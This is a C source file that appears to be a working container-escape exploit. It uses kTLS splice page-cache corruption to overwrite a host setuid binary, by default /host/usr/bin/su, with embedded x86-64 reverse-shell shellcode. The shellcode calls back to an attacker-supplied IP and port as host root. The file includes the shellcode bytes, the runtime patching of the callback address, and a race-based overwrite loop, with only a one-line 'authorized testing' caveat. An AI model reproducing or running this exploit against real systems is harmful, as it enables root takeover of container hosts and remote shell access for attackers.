// SPDX-License-Identifier: MIT
// Docker-escapee variant of DirtyWrap (C port of DirtyWrap.py).
//
// Same kTLS page-cache corruption primitive, retargeted for container escape:
//   1. You pass the path of a HOST-owned setuid binary that is visible from
//      inside the container (read-only bind mount / mounted host root, etc).
//      Only O_RDONLY access is needed - the splice path corrupts the shared
//      page cache without writing to the file or needing CAP_SYS_ADMIN.
//   2. Its page-cache pages are overwritten with a reverse-shell stub:
//      setuid(0) -> socket() -> connect(IP,PORT) -> dup2 x3 -> execve("/bin/sh")
//   3. When the HOST executes that binary (cron, admin sudo, a service
//      restart, ...), the stub runs as HOST root and calls back to you.
//
// The kernel page cache is shared between container and host, so the corrupted
// page is what the host executes. `echo 3 > /proc/sys/vm/drop_caches` restores
// the original file.
//
// Usage: DirtyWrapDocker [host_target] [attacker_ip] [attacker_port]
// Defaults below. For authorized testing only. Not executed here.

#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <unistd.h>

// --- pinned Linux ABI constants (identical to the Python original) ----------
#define SOL_TCP       6
#define TCP_ULP       31
#define SOL_TLS       282
#define TLS_TX        1
#define MSG_MORE_OURS 0x8000
#define MSG_DONTWAIT_OURS 0x40
#define SPLICE_F_MORE 4

// --- configurable defaults -------------------------------------------------
#ifndef DEFAULT_TARGET
#define DEFAULT_TARGET "/host/usr/bin/su"   // host binary, bind-mounted in
#endif
#ifndef DEFAULT_IP
#define DEFAULT_IP "127.0.0.1"              // attacker listener
#endif
#ifndef DEFAULT_PORT
#define DEFAULT_PORT 4444
#endif

static const unsigned char tls_crypto_info[40] = { 0x03, 0x03, 0x33, 0 };

// x86-64 reverse-shell stub. The six 0xFD bytes are patched at runtime with
// htons(port) + inet_addr(ip). No other 0xFD appears in the stub.
static unsigned char payload[] = {
    0x31,0xff,                          // xor edi,edi
    0x6a,0x69,0x58,0x0f,0x05,           // push 0x69; pop rax; syscall       -> setuid(0)
    0x31,0xd2,                          // xor edx,edx        (proto=0)
    0x6a,0x01,0x5e,                     // push 1; pop rsi    (SOCK_STREAM)
    0x6a,0x02,0x5f,                     // push 2; pop rdi    (AF_INET)
    0x6a,0x29,0x58,0x0f,0x05,           // push 41; pop rax; syscall        -> socket()
    0x89,0xc7,                          // mov edi,eax        (save fd)
    0x48,0x31,0xc0,                     // xor rax,rax
    0x50,0x50,                          // push rax; push rax (zeroed sockaddr_in[16])
    0x66,0xc7,0x04,0x24,0x02,0x00,      // mov word [rsp], 2 (sin_family)
    0x66,0xc7,0x44,0x24,0x02,0xfd,0xfd, // mov word [rsp+2], PORT   <-- patched
    0xc7,0x44,0x24,0x04,0xfd,0xfd,0xfd,0xfd, // mov dword [rsp+4], IP  <-- patched
    0x31,0xd2,                          // xor edx,edx
    0x6a,0x10,0x5a,                     // push 16; pop rdx  (addrlen)
    0x48,0x89,0xe6,                     // mov rsi,rsp
    0x6a,0x2a,0x58,0x0f,0x05,           // push 42; pop rax; syscall       -> connect()
    0x31,0xf6,                          // xor esi,esi        (fd -> 0)
    0x6a,0x21,0x58,0x0f,0x05,           // push 33; pop rax; syscall       -> dup2
    0x6a,0x01,0x5e,                     // push 1; pop rsi    (fd -> 1)
    0x6a,0x21,0x58,0x0f,0x05,           // dup2
    0x6a,0x02,0x5e,                     // push 2; pop rsi    (fd -> 2)
    0x6a,0x21,0x58,0x0f,0x05,           // dup2
    0x31,0xd2,                          // xor edx,edx        (envp=NULL)
    0x52,                               // push rdx           (argv terminator)
    0x48,0xb8,0x2f,0x62,0x69,0x6e,0x2f,0x73,0x68,0x00, // movabs rax,"/bin/sh\0"
    0x50,                               // push rax
    0x48,0x89,0xe7,                     // mov rdi,rsp        (filename)
    0x52,                               // push rdx           (NULL)
    0x57,                               // push rdi           (argv[0])
    0x48,0x89,0xe6,                     // mov rsi,rsp        (argv)
    0x6a,0x3b,0x58,0x0f,0x05            // push 59; pop rax; syscall       -> execve()
};
static int payload_len = (int)sizeof(payload);
static const char *target_path;

static void die(const char *msg) { perror(msg); exit(1); }

static void patch_stub(const char *ip, int port) {
    uint16_t p = htons((uint16_t)port);
    uint32_t a = inet_addr(ip);
    if (a == INADDR_NONE) {
        fprintf(stderr, "bad attacker IP: %s\n", ip);
        exit(1);
    }
    unsigned char rep[6] = {
        (unsigned char)(p & 0xff), (unsigned char)(p >> 8),
        (unsigned char)(a & 0xff), (unsigned char)((a >> 8) & 0xff),
        (unsigned char)((a >> 16) & 0xff), (unsigned char)((a >> 24) & 0xff)
    };
    // The two port markers and four IP markers are separated by the
    // `mov dword [rsp+4], imm32` opcode, so patch each marker individually.
    int j = 0;
    for (int i = 0; i < payload_len && j < 6; i++) {
        if (payload[i] == 0xfd) payload[i] = rep[j++];
    }
    if (j != 6) {
        fprintf(stderr, "stub patch markers not found (%d/6)\n", j);
        exit(1);
    }
}

// --- shared state with the race-route helper thread -------------------------
static volatile int step = 0;
static unsigned char payload_box[16];
static int payload_box_len = 1;
static int sock_fd, sp_a_fd, sp_b_fd, pipe_r, pipe_w;
static uint64_t entry_off;

static void barrier(void) { __asm__ volatile("" ::: "memory"); }

static void *race_sender(void *arg) {
    (void)arg;
    for (;;) {
        if (step == 1) {
            send(sock_fd, payload_box, 1, MSG_MORE_OURS);
            barrier();
            step = 2;
        } else if (step == 3) {
            send(sock_fd, payload_box, (size_t)payload_box_len, MSG_MORE_OURS);
            barrier();
            step = 4;
        }
        sched_yield(); // approximates Python's frequent GIL switching
    }
    return NULL;
}

// Index of first payload byte not yet written, or -1 once fully written.
static int first_wrong_byte(int fd) {
    unsigned char cur[sizeof(payload)];
    ssize_t got = pread(fd, cur, sizeof(cur), (off_t)entry_off);
    if (got < 0) die("pread");
    for (int i = 0; i < payload_len; i++) {
        if (i >= (int)got || cur[i] != payload[i]) return i;
    }
    return -1;
}

int main(int argc, char **argv) {
    const char *ip = (argc > 2) ? argv[2] : DEFAULT_IP;
    int port = (argc > 3) ? atoi(argv[3]) : DEFAULT_PORT;
    target_path = (argc > 1) ? argv[1] : DEFAULT_TARGET;
    patch_stub(ip, port);

    // --- open the HOST target and locate the code to overwrite --------------
    int target = open(target_path, O_RDONLY);
    if (target < 0) die("open host target");

    unsigned char ebuf[8];
    if (pread(target, ebuf, 8, 24) != 8) die("pread ELF entry");
    entry_off = 0;
    for (int i = 0; i < 8; i++) entry_off |= ((uint64_t)ebuf[i]) << (8 * i);

    // --- kTLS socket: loopback self-connect ---------------------------------
    sock_fd = socket(AF_INET, SOCK_STREAM, 0);
    if (sock_fd < 0) die("socket");

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_ANY);
    addr.sin_port = 0;
    if (bind(sock_fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) die("bind");
    socklen_t alen = sizeof(addr);
    if (getsockname(sock_fd, (struct sockaddr *)&addr, &alen) < 0) die("getsockname");
    if (connect(sock_fd, (struct sockaddr *)&addr, alen) < 0) die("connect");

    // Autoload tls.ko via bonding (best-effort: often blocked inside containers).
    if (system("aa-exec -p rpm unshare -Urn ip l a x type bond 2>/dev/null || "
               "unshare -Urn ip l a x type bond 2>/dev/null") != 0) {
        /* ignore: tls may already be loaded, or userns may be disallowed */
    }

    if (setsockopt(sock_fd, SOL_TCP, TCP_ULP, "tls", strlen("tls")) < 0)
        die("setsockopt TCP_ULP (is tls.ko loaded?)");
    if (setsockopt(sock_fd, SOL_TLS, TLS_TX, tls_crypto_info, sizeof(tls_crypto_info)) < 0)
        die("setsockopt TLS_TX");

    // --- plumbing -----------------------------------------------------------
    int fds[2];
    if (pipe(fds) < 0) die("pipe");
    pipe_r = fds[0]; pipe_w = fds[1];
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, fds) < 0) die("socketpair");
    sp_a_fd = fds[0]; sp_b_fd = fds[1];

    static unsigned char gadget_buf[4096];
    struct iovec gadget_iov = { .iov_base = gadget_buf, .iov_len = 1 };

    pthread_t tid;
    if (pthread_create(&tid, NULL, race_sender, NULL) != 0) die("pthread_create");

    // --- main overwrite loop ------------------------------------------------
    int deterministic = 1;
    int pos = first_wrong_byte(target);
    unsigned char *recv_buf = malloc(1 << 20);
    if (!recv_buf) die("malloc");

    while (pos >= 0) {
        size_t n = (size_t)(payload_len - pos);
        size_t room = 4096 - ((entry_off + pos) % 4096);
        if (n > room) n = room;

        if (deterministic) {
            if (lseek(target, (off_t)(entry_off + pos), SEEK_SET) == (off_t)-1) die("lseek");
            if (splice(target, NULL, pipe_w, NULL, n, 0) < 0) die("splice target");
            if (splice(pipe_r, NULL, sock_fd, NULL, n, SPLICE_F_MORE) < 0) die("splice to sock");
            if (send(sp_a_fd, "CCCCCCCCCCCCCCCC", 16, 0) < 0) die("send sp_a");
            if (splice(sp_b_fd, NULL, pipe_w, NULL, 16, 0) < 0) die("splice sp_b");
            if (splice(pipe_r, NULL, sock_fd, NULL, 16, SPLICE_F_MORE) < 0) die("splice adj");
            if (send(sock_fd, payload + pos, n, MSG_MORE_OURS) < 0) die("send payload");
        } else {
            if (n > 15) n = 15;
            size_t filler = 16 - n;
            payload_box[0] = 0x90;
            memcpy(payload_box + 1, payload + pos, n);
            payload_box_len = (int)(1 + n);

            barrier();
            step = 1;
            while (step != 2) { barrier(); sched_yield(); }
            if (send(sp_a_fd, "CCCCCCCCCCCCCCCC", filler, 0) < 0) die("send filler");
            if (lseek(target, (off_t)(entry_off + pos), SEEK_SET) == (off_t)-1) die("lseek race");
            if (splice(target, NULL, pipe_w, NULL, n, 0) < 0) die("splice target race");
            if (splice(sp_b_fd, NULL, pipe_w, NULL, filler, 0) < 0) die("splice sp_b race");
            if (vmsplice(pipe_w, &gadget_iov, 1, 0) < 0) die("vmsplice");
            barrier();
            step = 3;
            if (splice(pipe_r, NULL, sock_fd, NULL, n + filler + 1, 0) < 0) die("splice race to sock");
            while (step != 4) { barrier(); sched_yield(); }
            step = 0;
        }

        if (send(sock_fd, "Z", 1, 0) < 0) die("send flush");
        if (recv(sock_fd, recv_buf, (1 << 20), MSG_DONTWAIT_OURS) < 0) { /* nonblocking */ }

        int nxt = first_wrong_byte(target);
        if (deterministic && nxt == pos) deterministic = 0;
        pos = nxt;
    }

    free(recv_buf);
    pthread_cancel(tid);

    // Do NOT exec the target here: that would only give root *inside* the
    // container. The corrupted page is already live in the host's page cache;
    // wait for the host to run the binary and trigger the callback.
    fprintf(stderr,
            "[+] %s page cache patched at offset %llu with callback %s:%d\n"
            "[+] waiting for the HOST to execute it (cron/admin/service)...\n",
            target_path, (unsigned long long)entry_off, ip, port);
    for (;;) pause();
    return 0;
}
